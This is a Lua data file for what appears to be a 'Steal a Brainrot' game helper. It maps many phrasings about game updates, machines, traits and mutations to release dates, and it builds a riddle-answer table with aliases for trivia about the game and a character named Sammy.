    ["1st craft"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["1st craft machine"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["1st fuse"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["1st fuse machine"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["1st lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["1st machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["1st machine added"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["2026 trait"] = {date = "december2025", day = "", month = "december", year = "2025"},
    ["26 trait"] = {date = "december2025", day = "", month = "december", year = "2025"},
    ["2nd fuse"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["2nd fuse machine"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["3rd fuse"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["3rd fuse machine"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["4th fuse"] = {date = "march2026", day = "7", month = "march", year = "2026"},
    ["4th fuse machine"] = {date = "march2026", day = "7", month = "march", year = "2026"},
    ["4th of july trait"] = {date = "july2025", day = "4", month = "july", year = "2025"},
    ["5th fuse"] = {date = "may2026", day = "23", month = "may", year = "2026"},
    ["5th fuse machine"] = {date = "may2026", day = "23", month = "may", year = "2026"},
    ["admin machine"] = {date = "november2025", day = "29", month = "november", year = "2025"},
    ["anniversary trait"] = {date = "may2026", day = "", month = "may", year = "2026"},
    ["asteroid trait"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["bee block"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee lucky"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee lucky block"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee lucky block brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee lucky block in sab"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee lucky block in the game"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee lucky blocks"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee shop brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bee update brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best bee brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best bee lucky block brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best bee shop brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot added last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot added last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot from bee lucky block"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot in bee lucky block"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot released last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot released last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot that was added last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot that was added last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot that was released last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best brainrot that was released last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["best looking mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["best looking mutation on meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["best mutation for meowl visually"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["best visual mutation for favorite brainrot"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["best visual mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["best visual mutation for my favorite brainrot"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["best visual mutation on meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["bloodrot"] = {date = "june2025", day = "7", month = "june", year = "2025"},
    ["bloodrot mutation"] = {date = "june2025", day = "7", month = "june", year = "2025"},
    ["blue egg trait"] = {date = "april2026", day = "", month = "april", year = "2026"},
    ["bombardiro trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["brainrot added last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot added last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot god lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["brainrot released last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot released last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot that was added last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot that was added last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot that was released last saturday"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["brainrot that was released last week"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["bruno mars concert trait"] = {date = "january2026", day = "17", month = "january", year = "2026"},
    ["bruno mars trait"] = {date = "january2026", day = "17", month = "january", year = "2026"},
    ["bubblegum machine"] = {date = "july2025", day = "18", month = "july", year = "2025"},
    ["bubblegum trait"] = {date = "july2025", day = "18", month = "july", year = "2025"},
    ["bull trait"] = {date = "july2026", day = "25", month = "july", year = "2026"},
    ["bunny ears"] = {date = "april2026", day = "", month = "april", year = "2026"},
    ["bunny ears trait"] = {date = "april2026", day = "", month = "april", year = "2026"},
    ["candy mutation"] = {date = "july2025", day = "5", month = "july", year = "2025"},
    ["chipso"] = {date = "october2025", day = "21", month = "october", year = "2025"},
    ["chipso and queso"] = {date = "october2025", day = "21", month = "october", year = "2025"},
    ["chipso queso"] = {date = "october2025", day = "21", month = "october", year = "2025"},
    ["chocolate trait"] = {date = "february2026", day = "", month = "february", year = "2026"},
    ["comet struck"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["comet struck trait"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["concert trait"] = {date = "january2026", day = "17", month = "january", year = "2026"},
    ["crab rave"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["crab rave trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["craft"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["craft machine"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["crystal mutation"] = {date = "july2026", day = "25", month = "july", year = "2026"},
    ["cupid fuse"] = {date = "february2026", day = "7", month = "february", year = "2026"},
    ["cupid machine"] = {date = "february2026", day = "7", month = "february", year = "2026"},
    ["current fuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["cursed"] = {date = "january2026", day = "3", month = "january", year = "2026"},
    ["cursed mutation"] = {date = "january2026", day = "3", month = "january", year = "2026"},
    ["cyber"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["cyber admin"] = {date = "april2026", day = "25", month = "april", year = "2026"},
    ["cyber admin machine"] = {date = "april2026", day = "25", month = "april", year = "2026"},
    ["cyber craft"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["cyber craft machine"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["cyber mutation"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["cybercraft"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["divine admin"] = {date = "february2026", day = "28", month = "february", year = "2026"},
    ["divine admin machine"] = {date = "february2026", day = "28", month = "february", year = "2026"},
    ["divine fuse"] = {date = "march2026", day = "7", month = "march", year = "2026"},
    ["divine fuse machine"] = {date = "march2026", day = "7", month = "march", year = "2026"},
    ["divine halo trait"] = {date = "february2026", day = "", month = "february", year = "2026"},
    ["divine mutation"] = {date = "february2026", day = "21", month = "february", year = "2026"},
    ["duels"] = {date = "january2026", day = "10", month = "january", year = "2026"},
    ["duels machine"] = {date = "january2026", day = "10", month = "january", year = "2026"},
    ["duels update"] = {date = "january2026", day = "10", month = "january", year = "2026"},
    ["egg incubator"] = {date = "april2026", day = "4", month = "april", year = "2026"},
    ["egg trait incubator"] = {date = "april2026", day = "4", month = "april", year = "2026"},
    ["extinct event trait"] = {date = "september2025", day = "13", month = "september", year = "2025"},
    ["extinct trait"] = {date = "september2025", day = "13", month = "september", year = "2025"},
    ["fat sammy"] = {date = "august2025", day = "12", month = "august", year = "2025"},
    ["fat sammy npc"] = {date = "august2025", day = "12", month = "august", year = "2025"},
    ["fav mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["favorite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["favourite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["fifth fuse"] = {date = "may2026", day = "23", month = "may", year = "2026"},
    ["fifth fuse machine"] = {date = "may2026", day = "23", month = "may", year = "2026"},
    ["fire trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["firework trait"] = {date = "july2025", day = "4", month = "july", year = "2025"},
    ["first craft"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["first craft machine"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["first fuse"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["first fuse machine"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["first lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["first machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["first machine added"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["first machine added to sab"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["first machine added to the game"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["first machine in game"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["first machine in sab"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["first machine in the game"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["fourth fuse"] = {date = "march2026", day = "7", month = "march", year = "2026"},
    ["fourth fuse machine"] = {date = "march2026", day = "7", month = "march", year = "2026"},
    ["fuse"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["fuse machine"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["fuse machine original"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["fuse machine return"] = {date = "january2026", day = "24", month = "january", year = "2026"},
    ["fuse return"] = {date = "january2026", day = "24", month = "january", year = "2026"},
    ["galaxy"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["galaxy mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["game created"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["game launched"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["game made"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["game release"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["game released"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["glitch trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["glitched trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["granny trait"] = {date = "march2026", day = "21", month = "march", year = "2026"},
    ["green egg trait"] = {date = "april2026", day = "", month = "april", year = "2026"},
    ["halo trait"] = {date = "february2026", day = "", month = "february", year = "2026"},
    ["headlesshorseman"] = {date = "february2026", day = "1", month = "february", year = "2026"},
    ["incubator machine"] = {date = "april2026", day = "4", month = "april", year = "2026"},
    ["indonesia trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["jack o lantern trait"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["jackolantern trait"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["johnpork"] = {date = "may2026", day = "1", month = "may", year = "2026"},
    ["last craft"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["last craft machine"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["last fuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["last fuse machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["latest craft"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["latest craft machine"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["latest fuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["latest fuse machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["lava mutation"] = {date = "july2025", day = "25", month = "july", year = "2025"},
    ["los taco block"] = {date = "november2025", day = "18", month = "november", year = "2025"},
    ["los taco blocks"] = {date = "november2025", day = "18", month = "november", year = "2025"},
    ["los trader"] = {date = "june2026", day = "11", month = "june", year = "2026"},
    ["los traders"] = {date = "june2026", day = "11", month = "june", year = "2026"},
    ["lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["lucky blocks"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["lucky pot trait"] = {date = "january2026", day = "", month = "january", year = "2026"},
    ["lucky trait"] = {date = "january2026", day = "", month = "january", year = "2026"},
    ["meowl"] = {date = "october2025", day = "1", month = "october", year = "2025"},
    ["molten mutation"] = {date = "july2025", day = "25", month = "july", year = "2025"},
    ["most op bee lucky block brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot from bee lucky block"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot in bee lucky block"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot released"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot that was added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot that was added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot that was released"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["most op brainrot that was released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["my fav mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["my favorite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["my favorite visual mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["my favourite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["my favourite visual mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["mythic lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["new year 2026 trait"] = {date = "december2025", day = "", month = "december", year = "2025"},
    ["new year fuse"] = {date = "december2025", day = "31", month = "december", year = "2025"},
    ["new year machine"] = {date = "december2025", day = "31", month = "december", year = "2025"},
    ["new years machine"] = {date = "december2025", day = "31", month = "december", year = "2025"},
    ["newest craft"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["newest craft machine"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["newest fuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["newest fuse machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["nyan cat"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["nyan cat trait"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["nyan trait"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["nyancat"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["og fuse machine"] = {date = "january2026", day = "24", month = "january", year = "2026"},
    ["oldest fuse"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["oldest machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["op brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot that was added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot that was added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["op brainrot that was released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["orange egg trait"] = {date = "orangeegg", day = "", month = "april", year = "2026"},
    ["orchideon"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["orchidox"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["original craft machine"] = {date = "september2025", day = "6", month = "september", year = "2025"},
    ["original fuse"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["original fuse machine"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["original lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["original machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["overall fav mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["overall favorite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["overall favourite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["phantom mutation"] = {date = "june2026", day = "13", month = "june", year = "2026"},
    ["pink egg trait"] = {date = "april2026", day = "", month = "april", year = "2026"},
    ["queso"] = {date = "october2025", day = "21", month = "october", year = "2025"},
    ["radioactive"] = {date = "november2025", day = "15", month = "november", year = "2025"},
    ["radioactive mutation"] = {date = "november2025", day = "15", month = "november", year = "2025"},
    ["rain trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["rain weather trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["rainbow fuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["rainbow fuse machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["rainbow machine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["rainbowfuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["rainbowmachine"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["recent fuse"] = {date = "june2025", day = "21", month = "june", year = "2025"},
    ["reindeer trait"] = {date = "december2025", day = "", month = "december", year = "2025"},
    ["revived fuse machine"] = {date = "january2026", day = "24", month = "january", year = "2026"},
    ["rip tombstone"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["rip tombstone trait"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["rng machine"] = {date = "august2026", day = "8", month = "august", year = "2026"},
    ["sab created"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["sab game release"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["sab launched"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["sab made"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["sab release"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["sab released"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["sammy fav mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["sammy favorite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["sammy favorite visual mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["sammy favourite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["sammys favorite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["sammys favorite visual mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["sammys favourite mutation"] = {date = "august2025", day = "23", month = "august", year = "2025"},
    ["santa fuse"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["santa hat trait"] = {date = "december2025", day = "", month = "december", year = "2025"},
    ["santa machine"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["santahat trait"] = {date = "december2025", day = "", month = "december", year = "2025"},
    ["santas fuse"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["santas fuse machine"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["second fuse"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["second fuse machine"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["secret lucky block"] = {date = "july2025", day = "12", month = "july", year = "2025"},
    ["shark trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["skeleton trait"] = {date = "september2025", day = "13", month = "september", year = "2025"},
    ["skibidi trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["skibiditoilet"] = {date = "december2025", day = "1", month = "december", year = "2025"},
    ["snow trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["snow weather trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["snowy trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["solar flare trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["spain event trait"] = {date = "july2026", day = "25", month = "july", year = "2026"},
    ["spain trait"] = {date = "july2026", day = "25", month = "july", year = "2026"},
    ["spyderelephant"] = {date = "may2026", day = "1", month = "may", year = "2026"},
    ["starfall trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["starfall weather trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["steal a brainrot created"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["steal a brainrot game"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["steal a brainrot launched"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["steal a brainrot made"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["steal a brainrot release"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["steal a brainrot released"] = {date = "may2025", day = "16", month = "may", year = "2025"},
    ["strawberryelephant"] = {date = "august2025", day = "1", month = "august", year = "2025"},
    ["strongest brainrot added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["strongest brainrot added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["strongest brainrot recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["strongest brainrot released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["strongest brainrot that was added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["strongest brainrot that was added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["strongest brainrot that was released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["summer fuse"] = {date = "may2026", day = "23", month = "may", year = "2026"},
    ["summer fuse machine"] = {date = "may2026", day = "23", month = "may", year = "2026"},
    ["taco block"] = {date = "september2025", day = "16", month = "september", year = "2025"},
    ["taco blocks"] = {date = "november2025", day = "18", month = "november", year = "2025"},
    ["taco lucky block"] = {date = "september2025", day = "16", month = "september", year = "2025"},
    ["taco merchant"] = {date = "august2026", day = "18", month = "august", year = "2026"},
    ["taco merchant npc"] = {date = "august2026", day = "18", month = "august", year = "2026"},
    ["taco shop"] = {date = "august2026", day = "18", month = "august", year = "2026"},
    ["taco trait"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["taco tuesday lucky block"] = {date = "september2025", day = "16", month = "september", year = "2025"},
    ["taco tuesday trait"] = {date = "june2025", day = "28", month = "june", year = "2025"},
    ["the best visual mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["the best visual mutation on meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["the most op brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot that was added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot that was added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the most op brainrot that was released recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the op brainrot"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the op brainrot added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the op brainrot added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the op brainrot that was added"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["the op brainrot that was added recently"] = {date = "august2026", day = "22", month = "august", year = "2026"},
    ["third fuse"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["third fuse machine"] = {date = "december2025", day = "6", month = "december", year = "2025"},
    ["tombstone trait"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["trade machine"] = {date = "february2026", day = "21", month = "february", year = "2026"},
    ["trade plaza"] = {date = "june2026", day = "13", month = "june", year = "2026"},
    ["trading machine"] = {date = "june2026", day = "11", month = "june", year = "2026"},
    ["trait incubator"] = {date = "april2026", day = "4", month = "april", year = "2026"},
    ["tung tung"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["tung tung attack"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["tung tung trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["tung tung zombie"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["valentine fuse"] = {date = "february2026", day = "14", month = "february", year = "2026"},
    ["valentine machine"] = {date = "february2026", day = "14", month = "february", year = "2026"},
    ["valentine trait"] = {date = "february2026", day = "", month = "february", year = "2026"},
    ["valentines machine"] = {date = "february2026", day = "14", month = "february", year = "2026"},
    ["visually best mutation for meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["visually best mutation on meowl"] = {date = "april2026", day = "18", month = "april", year = "2026"},
    ["witch"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["witch fuse"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["witch fuse machine"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["witch machine"] = {date = "october2025", day = "11", month = "october", year = "2025"},
    ["witching hour"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["witching hour trait"] = {date = "october2025", day = "", month = "october", year = "2025"},
    ["yin yang"] = {date = "september2025", day = "27", month = "september", year = "2025"},
    ["yin yang mutation"] = {date = "september2025", day = "27", month = "september", year = "2025"},
    ["yinyang"] = {date = "september2025", day = "27", month = "september", year = "2025"},
    ["yinyang mutation"] = {date = "september2025", day = "27", month = "september", year = "2025"},
    ["zombie trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
}

-- Current answers and aliases.
RiddleDatabase["my age"] = "24"
RiddleDatabase["year i was born"] = RiddleDatabase["birth year"]
RiddleDatabase["year i was born in"] = RiddleDatabase["birth year"]
RiddleDatabase["my birth year"] = RiddleDatabase["birth year"]
RiddleDatabase["my year of birth"] = RiddleDatabase["birth year"]
RiddleDatabase["year of my birth"] = RiddleDatabase["birth year"]
RiddleDatabase["what year was i born"] = RiddleDatabase["birth year"]
RiddleDatabase["what year i was born"] = RiddleDatabase["birth year"]
RiddleDatabase["which year was i born"] = RiddleDatabase["birth year"]
RiddleDatabase["my name"] = "Sammy"
RiddleDatabase["my favorite color"] = RiddleDatabase["favorite color"] or "blue"
RiddleDatabase["my color of my avatar"] = "red"
RiddleDatabase["my avatar color"] = "red"

-- Corrected general answers and personal-question aliases.
local RiddleFactRevision = "2026-10-10-strawberry-headless-nova-dragonskeletonini-meowl-eclipse-reaper-noob-lavacca-money-taco-steak-birthdate-series2-griffin"
local RiddleFactKeys = {}
local RiddleRarityFactRevision = "2026-10-10-dragon-secret-rarities"
local RiddleRarityFactKeys = {}
local RiddleBirthDateFactRevision = "2026-10-10-birth-date-day-month-birth-date-full"
local RiddleBirthDateFactKeys = {}
local RiddleLuckyBlockFactRevision = "2026-10-10-skull-new-lucky-block-dragonskeletonini"
local RiddleLuckyBlockFactKeys = {}
local function registerRiddleFact(question, answer, keyset)
    for _, prefix in ipairs({"", "the ", "what ", "what is ", "what is the ", "whats ", "whats the ",
        "which ", "which is ", "which is the ", "tell me ", "tell me the ", "the answer to "}) do
        local alias = prefix .. question
        RiddleDatabase[alias] = answer
        RiddleFactKeys[alias] = true
        if keyset then keyset[alias] = true end
    end
end
registerRiddleFact("best minifigure thats new in series 2", "griffin")
registerRiddleFact("best minifigure that is new in series 2", "griffin")
registerRiddleFact("best minifigure in series 2 dlc", "griffin")
for _, name in ipairs({"dragonskeletonini", "dragon skeletonini", "dragoncannelloni", "dragon cannelloni"}) do
    for _, question in ipairs({name .. " rarity", name .. "s rarity", "rarity of " .. name,
        "rarity is " .. name, name .. " category", name .. "s category", "category of " .. name, "category is " .. name}) do
        registerRiddleFact(question, "secret", RiddleRarityFactKeys)
    end
end
for _, subject in ipairs({"best brainrot", "strongest brainrot", "most op brainrot", "op brainrot", "top brainrot"}) do
    for _, suffix in ipairs({"", " in game", " in the game", " in", " in the"}) do
        registerRiddleFact(subject .. suffix, "strawberryelephant")
    end
end
registerRiddleFact("most op", "strawberryelephant")
for _, suffix in ipairs({"", " in game", " in the game"}) do
    registerRiddleFact("rarest brainrot" .. suffix, "headlesshorseman")
end
for _, question in ipairs({"cat name", "cats name", "my cat", "my cat name", "my cats name",
    "name of my cat", "my cat called", "sammy cat", "sammy cat name", "sammy cats name",
    "sammys cat", "sammys cat name", "sammys cats name", "name of sammy cat", "name of sammys cat"}) do
    registerRiddleFact(question, "nova")
end
for _, question in ipairs({"my favorite brainrot", "my favourite brainrot", "sammy favorite brainrot",
    "sammy favourite brainrot", "sammys favorite brainrot", "sammys favourite brainrot",
    "favorite brainrot of sammy", "favourite brainrot of sammy"}) do
    registerRiddleFact(question, "meowl")
end
for _, question in ipairs({"new mutation that was added recently", "new mutation added recently",
    "mutation that was added recently", "mutation added recently", "recent mutation",
    "recently added mutation", "latest mutation added recently"}) do
    registerRiddleFact(question, "eclipse")
end
